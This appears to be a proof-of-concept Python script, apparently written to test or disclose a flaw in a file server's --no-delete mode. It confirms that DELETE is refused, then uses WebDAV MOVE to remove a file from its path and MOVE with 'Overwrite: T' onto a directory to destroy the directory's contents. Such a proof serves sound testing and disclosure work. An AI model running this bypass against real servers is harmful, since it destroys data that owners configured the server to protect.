import sys, uuid, urllib.request, urllib.error, urllib.parse

base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8000"
u = urllib.parse.urlsplit(base)
dav = sys.argv[2].rstrip("/") if len(sys.argv) > 2 else "%s://%s:8001" % (u.scheme, u.hostname)

def req(method, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def exists(path):
    s, _ = req("PROPFIND", dav + path, headers={"Depth": "0"})
    return s == 207

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

t = uuid.uuid4().hex[:8]
victim = "/victim_%s.txt" % t
moved = "/moved_%s.txt" % t
d = "/dir_%s" % t
inner = d + "/inner.txt"

# setup: uploads are allowed under --no-delete
s, _ = req("PUT", base + victim, b"important data\n")
if s not in (200, 201): fail("HTTP PUT victim -> %s" % s)
s, _ = req("MKCOL", dav + d + "/")
if s != 201: fail("MKCOL -> %s" % s)
s, _ = req("PUT", dav + inner, b"inner data\n")
if s not in (200, 201): fail("PUT inner -> %s" % s)
if not (exists(victim) and exists(inner)): fail("setup files missing")

# control: delete is denied on both ports, files survive
s1, _ = req("DELETE", base + victim)
s2, _ = req("DELETE", dav + victim)
s3, _ = req("DELETE", dav + d + "/")
print("control: HTTP DELETE=%s WebDAV DELETE file=%s dir=%s" % (s1, s2, s3))
if s1 != 403 or s2 != 403 or s3 != 403: fail("server not in --no-delete mode")
if not (exists(victim) and exists(inner)): fail("control deleted something")
print("control OK: --no-delete denies DELETE; files still present")

# gap 1: MOVE removes the existing file from its path
s, _ = req("MOVE", dav + victim, headers={"Destination": dav + moved})
print("WebDAV MOVE %s -> %s: %s" % (victim, moved, s))
gap1 = s in (201, 204) and not exists(victim)
print("gap1 (original path removed):", gap1)

# gap 2: MOVE with Overwrite: T onto an existing directory destroys the whole tree
s, _ = req("MOVE", dav + moved, headers={"Destination": dav + d, "Overwrite": "T"})
print("WebDAV MOVE %s -> %s (Overwrite: T): %s" % (moved, d, s))
gap2 = s in (201, 204) and not exists(inner)
print("gap2 (directory %s and %s destroyed):" % (d, inner), gap2)

if gap1 and gap2:
    print("PROOF: OK"); sys.exit(0)
fail("gap not shown")
